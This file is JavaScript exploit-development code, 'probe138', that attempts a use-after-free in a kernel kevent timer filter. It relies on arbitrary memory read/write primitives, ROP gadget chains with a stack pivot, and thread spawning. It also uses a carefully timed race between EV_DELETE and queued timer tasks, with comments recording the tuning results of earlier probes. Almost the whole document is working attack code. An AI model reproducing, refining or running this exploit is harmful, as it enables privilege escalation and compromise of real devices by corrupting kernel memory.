// probe138 — EVFILT -15 UAF attempt with phase-separated producer and drain.
//
// probe136 (no ticklers): 384 past-deadline decoys, arm 2.70 us/attach, the
// worker keeps up (358/384 done by arm end).
// probe137 (6 ticklers, past deadlines): the ticklers slow the *attach* to
// 6.12 us and leave a ~300 us drain tail - the worker is now slower than the
// producer, but the producer got contaminated too.
//
// This probe separates the phases:
//
//   1. Arm 768 decoy -15 knotes with ts = +10 ms.  No ticklers yet: the
//      producer runs at the fast (future-deadline) attach rate, and the
//      deadlines stay future so the timer thread is idle during the arm.
//      Because every entry shares one relative ts, deadline_i = attach_i+10 ms
//      -> they expire over the arm's own duration (~2.7 ms) at the fast attach
//      spacing, ending at ~12.7 ms.
//   2. Spawn 8 blocking-GET ticklers on the decoy kqueue.  They are created
//      AFTER the decoy arm, so they only slow the drain, not the producer,
//      and have several ms to reach their blocking GET before the burst.
//   3. Arm 6 victims with ts = +9.8 ms.  Their deadline is anchored to this
//      same instant AND is after every decoy deadline (+10 ms from each
//      decoy's attach, i.e. the stream ends at arm_end+10 ms), so the timer
//      thread reaches the victim entries with no decoy wheel backlog and the
//      callout fires promptly.  (probe141: with the deadline inside the
//      stream the callout lagged ~2 ms and the delete cancelled an armed
//      timer instead of freeing a queued task.)
//   4. sleep 9.9 ms -> the wake lands ~0.1 ms after the victims fire, with
//      the decoy tasks still draining ahead of them.
//   5. getpid-sled sweep of {EV_DELETE victim j; EV_ADD 99 s fresh -15}
//      pairs, then a 100 ms sleep and a non-blocking GET oracle.
//
// With producer ~2.7 us and drain ~7 us the queue grows ~0.23 tasks/us over
// the 2.7 ms burst -> 300+ pending ahead of the victims, whose tasks then run
// ~2 ms after the wake, so the first deletes free the hooks while the tasks
// are still queued.
const P138_NDEC = 768;
const P138_NVIC = 6;
const P138_NTICK = 8;
const P138_SLEDS = [10, 30, 50, 60, 50, 30];
const P138_DEC_US = 10000;
const P138_VIC_US = 9700;
const P138_SLEEP1_US = 9800;
const P138_SLEEP2_US = 100000;
const P138_DEC_ID0 = 0x1000;
const P138_VIC_ID0 = 0x3000;
const P138_RCL_ID0 = 0x4000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETPID = S(0x1ba50);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac = (us) => (BigInt(us) * US) / 1000000n;

  const tsDec = m(16);
  write64(tsDec + 0, 0);
  write64(tsDec + 8, frac(P138_DEC_US));
  const tsVic = m(16);
  write64(tsVic + 0, 0);
  write64(tsVic + 8, frac(P138_VIC_US));
  const tsLong = m(16);
  write64(tsLong + 0, 99);
  write64(tsLong + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep1 = m(16);
  write64(tsSleep1 + 0, 0);
  write64(tsSleep1 + 8, BigInt(P138_SLEEP1_US) * 1000n);
  const tsSleep2 = m(16);
  write64(tsSleep2 + 0, 0);
  write64(tsSleep2 + 8, BigInt(P138_SLEEP2_US) * 1000n);

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P138_NDEC * 0x20);
  for (let i = 0; i < P138_NDEC; i++)
    chAt(decCh, i, P138_DEC_ID0 + i, -15, 0x1 | 0x10, 0, tsDec, 0);

  const vicCh = m(P138_NVIC * 0x20);
  for (let i = 0; i < P138_NVIC; i++)
    chAt(vicCh, i, P138_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic, 0);

  const sweepCh = m(P138_NVIC * 2 * 0x20);
  for (let j = 0; j < P138_NVIC; j++) {
    chAt(sweepCh, j * 2 + 0, P138_VIC_ID0 + j, -15, 0x2, 0, 0, 0);
    chAt(sweepCh, j * 2 + 1, P138_RCL_ID0 + j, -15, 0x1 | 0x10, 0, tsLong, 0);
  }

  const evbuf = m(8 * 0x20);
  const tv0 = m(16);
  const tv1 = m(16);
  const tv2 = m(16);
  const tv3 = m(16);

  // Tickler threads: blocking GET on the decoy kqueue, forever.
  const threads = [];
  for (let k = 0; k < P138_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0); // patched with the Kd fd slot
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0); // NULL timeout: block until a decoy activates
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  // 1) decoy burst, future deadline, no ticklers yet
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P138_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  calls.push({ raw: [t.pop_rdi, tv0, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv0' });

  // 3) only now spawn the drain-slowing ticklers
  for (let k = 0; k < P138_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  calls.push({ raw: [t.pop_rdi, tv1, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv1' });

  // 3) now arm the victims: the ticklers are already blocked, and the victim
  //    deadline is anchored to this same instant so the wake/margin cancels.
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P138_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });
  calls.push({ raw: [t.pop_rdi, tv2, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv2' });

  // 4) wake just after the victims fire
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep1, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep1',
  });
  calls.push({ raw: [t.pop_rdi, tv3, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv3' });

  // 5) sweep; rdi = K again (sleep1 clobbered it)
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK2' });
  for (let j = 0; j < P138_NVIC; j++) {
    const sled = [];
    for (let i = 0; i < P138_SLEDS[j]; i++) sled.push(GETPID);
    if (sled.length) calls.push({ raw: sled, tag: 'sled' + j });
    const chg = sweepCh + j * 2 * 0x20;
    const swSlot = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, kSlot, MOV_EDI,
        t.pop_rsi, chg,
        t.pop_rdx, 2,
        t.pop_rcx, 0,
        KEVENT,
        t.pop_rdi, swSlot, t.store_rax,
      ],
      tag: 'sw' + j,
    });
  }

  // let the stale tasks drain, then oracle
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep2, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep2',
  });

  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'tv0', addr: tv0, length: 16 },
    { tag: 'tv1', addr: tv1, length: 16 },
    { tag: 'tv2', addr: tv2, length: 16 },
    { tag: 'tv3', addr: tv3, length: 16 },
  ];
  return calls;
}
